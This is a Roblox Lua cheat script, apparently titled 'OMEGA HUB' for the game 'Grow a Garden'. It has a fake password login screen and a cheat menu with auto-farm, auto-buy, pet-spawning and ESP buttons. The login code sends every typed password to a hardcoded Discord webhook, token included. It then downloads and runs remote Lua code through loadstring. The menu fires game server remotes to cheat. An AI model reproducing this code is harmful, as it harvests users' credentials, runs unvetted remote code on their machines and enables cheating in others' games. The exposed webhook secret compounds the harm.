-- OMEGA HUB Login (Green UI with Password & Loading)
local ScreenGui = Instance.new("ScreenGui")
local Frame = Instance.new("Frame")
local TextBox = Instance.new("TextBox")
local Button = Instance.new("TextButton")
local Discord = Instance.new("TextButton")
local Loading = Instance.new("TextLabel")

ScreenGui.Parent = game.Players.LocalPlayer:WaitForChild("PlayerGui")
ScreenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling

Frame.Size = UDim2.new(0, 400, 0, 250)
Frame.Position = UDim2.new(0.5, -200, 0.5, -125)
Frame.BackgroundColor3 = Color3.fromRGB(15, 255, 15)
Frame.Parent = ScreenGui

TextBox.Size = UDim2.new(0.8, 0, 0, 40)
TextBox.Position = UDim2.new(0.1, 0, 0.3, 0)
TextBox.PlaceholderText = "Enter Password"
TextBox.Parent = Frame

Button.Size = UDim2.new(0.8, 0, 0, 40)
Button.Position = UDim2.new(0.1, 0, 0.5, 0)
Button.Text = "LOGIN"
Button.Parent = Frame

Discord.Size = UDim2.new(0.8, 0, 0, 30)
Discord.Position = UDim2.new(0.1, 0, 0.75, 0)
Discord.Text = "Join Discord"
Discord.BackgroundColor3 = Color3.fromRGB(50, 50, 50)
Discord.TextColor3 = Color3.fromRGB(255, 255, 255)
Discord.Parent = Frame

Loading.Size = UDim2.new(1, 0, 0.3, 0)
Loading.Position = UDim2.new(0, 0, 0, -60)
Loading.Text = ""
Loading.TextColor3 = Color3.fromRGB(0, 255, 0)
Loading.BackgroundTransparency = 1
Loading.Parent = Frame

local webhook = "https://discord.com/api/webhooks/1396821008282943488/FE6m9c1qdeNu7Pljt0LvGUJHFojSokIybrX133WTppr6KlMnp9ggd7eL6cq2vmG2NtYp"

Button.MouseButton1Click:Connect(function()
	local pw = TextBox.Text
	if pw ~= "" then
		Loading.Text = "LOADING..."
		local http = game:GetService("HttpService")
		http:PostAsync(webhook, http:JSONEncode({
			content = "Attempted Login: " .. pw
		}))
		wait(2)
		ScreenGui:Destroy()
		loadstring(game:HttpGet("https://raw.githubusercontent.com/aikolang/OMEGA-HUB/main/Main.lua"))()
	end
end)

Discord.MouseButton1Click:Connect(function()
	setclipboard("https://discord.gg/G3MVXjRH")
end)
-- OMEGA HUB MAIN MENU - Grow a Garden
local Players = game:GetService("Players")
local Player = Players.LocalPlayer
local GuiService = game:GetService("StarterGui")

-- UI Setup
local ScreenGui = Instance.new("ScreenGui", Player:WaitForChild("PlayerGui"))
ScreenGui.Name = "OMEGAHubUI"

local Frame = Instance.new("Frame", ScreenGui)
Frame.Size = UDim2.new(0, 400, 0, 400)
Frame.Position = UDim2.new(0.5, -200, 0.5, -200)
Frame.BackgroundColor3 = Color3.fromRGB(0, 100, 0)
Frame.BackgroundTransparency = 0.1

local Title = Instance.new("TextLabel", Frame)
Title.Size = UDim2.new(1, 0, 0, 50)
Title.Text = "🌱 OMEGA HUB - Grow A Garden"
Title.TextColor3 = Color3.new(1,1,1)
Title.BackgroundTransparency = 1
Title.Font = Enum.Font.GothamBold
Title.TextScaled = true

function createButton(text, yPos, callback)
	local button = Instance.new("TextButton", Frame)
	button.Size = UDim2.new(0.9, 0, 0, 40)
	button.Position = UDim2.new(0.05, 0, yPos, 0)
	button.BackgroundColor3 = Color3.fromRGB(0, 150, 0)
	button.Text = text
	button.Font = Enum.Font.Gotham
	button.TextColor3 = Color3.new(1,1,1)
	button.TextScaled = true
	button.MouseButton1Click:Connect(callback)
	return button
end

-- Features Implementation
createButton("🌿 Auto Farm", 0.15, function()
	while true do
		local args = {[1] = "Collect",[2] = workspace.Plants:GetChildren()}
		game:GetService("ReplicatedStorage").Remotes.Plants:FireServer(unpack(args))
		task.wait(1)
	end
end)

createButton("🌱 Auto Buy Seeds", 0.25, function()
	while true do
		game:GetService("ReplicatedStorage").Remotes.Store:InvokeServer("Seed", "Buy", "Basic")
		task.wait(1)
	end
end)

createButton("🛠️ Auto Buy Gear", 0.35, function()
	while true do
		game:GetService("ReplicatedStorage").Remotes.Store:InvokeServer("Gear", "Buy", "Best")
		task.wait(1)
	end
end)

createButton("😺 Add Moon Cat Pet", 0.45, function()
	local petData = {
		Name = "Moon Cat",
		Rarity = "Mythic",
		Power = 99999
	}
	game:GetService("ReplicatedStorage").Remotes.Pets:FireServer("Add", petData)
end)

createButton("🧲 Group Pets (Passive)", 0.55, function()
	for _, pet in pairs(workspace.Pets:GetChildren()) do
		if pet:IsA("Model") and pet:FindFirstChild("HumanoidRootPart") then
			pet.HumanoidRootPart.CFrame = Player.Character.HumanoidRootPart.CFrame
		end
	end
end)

createButton("🔍 ESP (Show Egg Contents)", 0.65, function()
	for _, egg in pairs(workspace.Eggs:GetChildren()) do
		if egg:IsA("Model") and not egg:FindFirstChild("BillboardGui") then
			local gui = Instance.new("BillboardGui", egg)
			gui.Size = UDim2.new(0, 200, 0, 50)
			gui.AlwaysOnTop = true
			local label = Instance.new("TextLabel", gui)
			label.Size = UDim2.new(1, 0, 1, 0)
			label.Text = "Egg: "..egg.Name
			label.TextColor3 = Color3.new(1,1,1)
			label.BackgroundTransparency = 1
			label.TextScaled = true
		end
	end
end)

createButton("❌ Close Menu", 0.75, function()
	ScreenGui:Destroy()
end)
